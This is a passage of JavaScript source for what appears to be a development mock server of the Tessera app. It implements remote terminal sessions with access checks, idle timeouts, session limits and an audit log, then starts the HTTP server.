      termEmit(t, '^C\r\n' + termPrompt(t));
    } else if (seqm === '\x04') {
      if (!t.line) return termEnd(t, 0, 'exited with code 0');
    } else if (seqm === '\t') {
      termEmit(t, '\x07');
    }
  }
  flush();
}
function termOwned(p, conn) {
  const T = termState();
  const id = String(need(p, 'id'));
  const t = T.terms.get(id);
  // Claude Code's setup is two fixed programs, not a shell: any paired device's own connection.
  const setup = id.startsWith('claude-');
  if (!setup && termFromBrowser(conn)) throw new RpcError('unauthorized', TERM_FROM_BROWSER);
  if (!setup && !T.private) throw new RpcError('unauthorized', "terminals open only over an end-to-end encrypted connection (the Tessera app) or on the server itself; this connection passes through something that could read it");
  if (!t || t.owner !== conn?.deviceId) {
    const e = T.ended.get(id);
    throw notFound(e && e.owner === conn?.deviceId ? `that terminal ended: ${e.reason}` : "that terminal isn't open any more");
  }
  return t;
}
function termDetach(t) {
  if (!t.conn) return;
  t.lastConn = t.conn;
  t.conn = null;
  t.acked = t.produced;
  clearTimeout(t.graceTimer);
  t.away_at = now();
  if (!t.runs) t.graceTimer = setTimeout(() => termEnd(t, null, `closed because nothing ran in it and no device showed it for ${Math.round(termState().grace_ms / 60000)} min`), termState().grace_ms);
}
connGone.add((conn) => {
  if (!state.terminals) return;
  for (const t of state.terminals.terms.values()) if (t.conn === conn) termDetach(t);
});
function termIdle(t) {
  const T = termState();
  clearTimeout(t.idleTimer);
  if (T.idle_ms > 0) t.idleTimer = setTimeout(() => termEnd(t, null, 'closed after 30 min without typing'), T.idle_ms);
}
Object.assign(handlers, {
  terminal_status(_p, conn) {
    return termStatus(conn);
  },
  set_terminal_settings(p, conn) {
    const T = termState();
    if (termFromBrowser(conn)) throw new RpcError('unauthorized', TERM_FROM_BROWSER);
    const s = need(p, 'settings');
    const access = oneOf(String(s.access ?? 'off'), ['off', 'sandboxed', 'full'], 'access');
    const rank = { off: 0, sandboxed: 1, full: 2 };
    if (!T.private && rank[access] > rank[T.settings.access]) throw new RpcError('unauthorized', 'terminals can be turned on, or given more, only from the Tessera app or on the server itself; this connection passes through something that could change it');
    if (access !== 'off' && !T.supported) throw badRequest("terminals aren't available on Windows servers yet");
    if (access === 'sandboxed' && !T.sandbox_ok) throw badRequest("the command sandbox is off or incomplete on this server, so terminals can't be kept in it here");
    if (access === 'full' && T.strict) throw badRequest('this server runs everything in the sandbox (sandbox = "strict"), so terminals can only be sandboxed');
    T.settings = { access, idle_minutes: Math.max(15, Math.min(240, Number(s.idle_minutes) || 30)) };
    if (access === 'off') for (const t of [...T.terms.values()]) if (!t.machine && !t.setup) termEnd(t, null, 'terminals were turned off on this server');
    if (access === 'sandboxed') for (const t of [...T.terms.values()]) if (!t.machine && !t.setup && !t.sandboxed) termEnd(t, null, 'terminals here are sandboxed now');
    return termStatus(conn);
  },
  terminal_open(p, conn) {
    const T = termState();
    if (!conn?.deviceId) throw new RpcError('unauthorized', 'terminals open only from one of your paired devices');
    if (termFromBrowser(conn)) throw new RpcError('unauthorized', TERM_FROM_BROWSER);
    if (!T.private) throw new RpcError('unauthorized', "terminals open only over an end-to-end encrypted connection (the Tessera app) or on the server itself; this connection passes through something that could read it");
    const machine = p?.machine ? String(p.machine) : null;
    let place = 'Mock server';
    let sandboxed = T.settings.access === 'sandboxed';
    if (machine) {
      const m = machinesState().find((x) => x.id === machine);
      if (!m) throw notFound("that machine isn't known here any more");
      if (!m.online) throw badRequest(`${m.name} is offline`);
      if (m.paused) throw badRequest(`${m.name} is paused; it can be resumed in Settings → Devices`);
      if (!m.scope.terminal || m.scope.terminal === 'off') throw new RpcError('unauthorized', `terminals are off on ${m.name}; only that computer can turn them on (Settings → Devices → This computer)`);
      place = m.name;
      sandboxed = m.scope.terminal === 'sandboxed';
    } else if (T.settings.access === 'off') {
      throw new RpcError('unauthorized', 'terminals are off on this server; they can be turned on in Settings → Privacy & safety → What commands can reach');
    }
    const there = () => [...T.terms.values()].filter((t) => !t.setup && (t.machine ?? null) === machine);
    const mine = () => there().filter((t) => t.owner === conn.deviceId);
    /** The one that was put away first, and where nothing runs, makes room. */
    const spare = (list) => list.filter((t) => !t.conn && !t.runs).sort((a, b) => a.away_at - b.away_at)[0];
    if (mine().length >= 4 && spare(mine())) termEnd(spare(mine()), null, 'closed to make room for another one');
    if (mine().length >= 4) throw badRequest('4 terminals of this device are open there already, the most allowed at once; end one first');
    if (there().length >= 16 && spare(there())) termEnd(spare(there()), null, 'closed to make room for another one');
    if (there().length >= 16) throw badRequest(`${there().length} terminals are open there already (from all your devices), the most allowed at once; end one first`);
    const id = `t${hex(11)}`;
    const t = {
      id, owner: conn.deviceId, conn, lastConn: conn, machine, place, sandboxed, started_at: now(),
      cols: Number(p?.cols) || 80, rows: Number(p?.rows) || 24, produced: 0, acked: 0, max_unacked: 0,
      kept: Buffer.alloc(0), line: '', inputs: [], flood: 0,
    };
    T.terms.set(id, t);
    T.audit.unshift({ id, opened_at: now(), device: state.devices.find((d) => d.id === conn.deviceId)?.name ?? 'a device', place, sandboxed, ended: '' });
    T.audit.length = Math.min(T.audit.length, 100);
    termIdle(t);
    // The first prompt may come before the answer (as on a real server).
    setTimeout(() => termState().terms.has(id) && termEmit(t, `Welcome to the mock terminal on ${place}.\r\n` + termPrompt(t)), 5);
    return termInfo(t);
  },
  terminal_attach(p, conn) {
    const t = termOwned(p, conn);
    if (state.dropAttach) {
      state.dropAttach = false;
      conn.destroy();
      return new Promise(() => {});
    }
    clearTimeout(t.graceTimer);
    t.conn = conn;
    t.lastConn = conn;
    t.cols = Number(p.cols) || t.cols;
    t.rows = Number(p.rows) || t.rows;
    const from = t.produced - t.kept.length;
    t.acked = from;
    const kept = t.kept;
    setTimeout(() => {
      if (t.conn !== conn || !clients.has(conn)) return;
      for (let i = 0; i < kept.length; i += 64 << 10) {
        const piece = kept.subarray(i, i + (64 << 10));
        conn.send({ event: { type: 'terminal_output', id: t.id, seq: from + i, data: piece.toString('base64') } });
      }
      termPump(t);
    }, 5);
    return termInfo(t);
  },
  terminal_detach(p, conn) {
    termDetach(termOwned(p, conn));
    return null;
  },
  terminal_input(p, conn) {
    const t = termOwned(p, conn);
    const data = String(need(p, 'data'));
    if (data.length > 64 << 10) throw badRequest('that is more than 64 KB at once; paste it in parts');
    termIdle(t);
    termType(t, data);
    return null;
  },
  terminal_resize(p, conn) {
    const t = termOwned(p, conn);
    t.cols = Math.max(2, Math.min(1000, Number(p.cols) || t.cols));
    t.rows = Math.max(1, Math.min(500, Number(p.rows) || t.rows));
    return null;
  },
  terminal_ack(p, conn) {
    const t = termOwned(p, conn);
    const upto = Math.min(Number(p.upto) || 0, t.produced);
    if (upto > t.acked) t.acked = upto;
    termPump(t);
    return null;
  },
  terminal_close(p, conn) {
    termEnd(termOwned(p, conn), null, 'closed');
    return null;
  },
  mock_terminal(p = {}) {
    const T = termState();
    for (const k of ['private', 'sandbox_ok', 'strict', 'supported']) if (typeof p[k] === 'boolean') T[k] = p[k];
    for (const k of ['grace_ms', 'idle_ms']) if (typeof p[k] === 'number') T[k] = p[k];
    if (p.end) {
      const t = T.terms.get(String(p.end.id));
      if (t) termEnd(t, p.end.code ?? null, String(p.end.reason ?? 'ended'));
    }
    if (p.restart) {
      for (const t of [...T.terms.values()]) termEnd(t, null, 'the server stopped');
      T.ended.clear();
      state.serverInfo.started_at = now();
    }
    return {
      settings: { ...T.settings },
      terms: [...T.terms.values()].map((t) => ({ id: t.id, owner: t.owner, conn: t.conn?.id ?? null, machine: t.machine, cols: t.cols, rows: t.rows, produced: t.produced, acked: t.acked, max_unacked: t.max_unacked, inputs: [...t.inputs], runs: t.runs ?? null })),
      audit: T.audit.map((a) => ({ ...a })),
    };
  },
});
{
  // A signed-out device's terminals end at once.
  const revoke = handlers.revoke_device;
  handlers.revoke_device = (p, conn) => {
    const out = revoke(p, conn);
    if (state.terminals) for (const t of [...state.terminals.terms.values()]) if (t.owner === p.id) termEnd(t, null, 'its device was signed out');
    return out;
  };
}
// ─── end of a terminal in a tile ─────────────────────────────────────────────

// ─── startup ────────────────────────────────────────────────────────────────
resetState();
startLocalApp();
const server = http.createServer((req, res) => {
  handleHttp(req, res).catch((err) => {
    console.error('[mock] http error:', err);
    if (!res.headersSent) sendJson(res, 500, { code: 'internal', message: String(err?.message ?? err) });
    else res.destroy();
  });
});
server.on('upgrade', handleUpgrade);
server.on('error', (err) => {
  console.error(`[mock] cannot listen on ${HOST}:${PORT}: ${err.message}`);
  process.exit(1);
});
server.listen(PORT, HOST, () => {
  const host = HOST.includes(':') ? `[${HOST}]` : HOST;
  log(`Tessera mock server listening on http://${host}:${PORT}`);
  log(`pair with code 123456 · ${state.sessions.size} seeded sessions · UI: ${statFile(DIST_DIR) ? DIST_DIR : 'not built (npm run build)'}`);
});
for (const sig of ['SIGINT', 'SIGTERM']) {
  process.on(sig, () => {
    log('shutting down');
    for (const c of [...clients]) c.destroy();
    server.close();
    process.exit(0);
  });
}

// Same consent boundary as engine/voice.rs; the mock never accepts cloud fallback.
function mockVoiceRoute(asked) {
  const choice = state.voice.engine;
  if (choice === 'off' || choice === 'device') throw badRequest('The server does not handle speech with this choice');
  const chosen = ['openai', 'openrouter', 'service'].includes(choice) ? choice : 'server';
  if (asked && asked !== 'server' && asked !== chosen) throw badRequest('Choose that speech service in Settings first');
  if ((asked || chosen) === 'openai' && !state.voice.openai_key) throw badRequest('No OpenAI API key is saved');
  if ((asked || chosen) === 'openrouter' && !state.voice.openrouter_key) throw badRequest('No OpenRouter API key is saved');
  return asked || chosen;
}
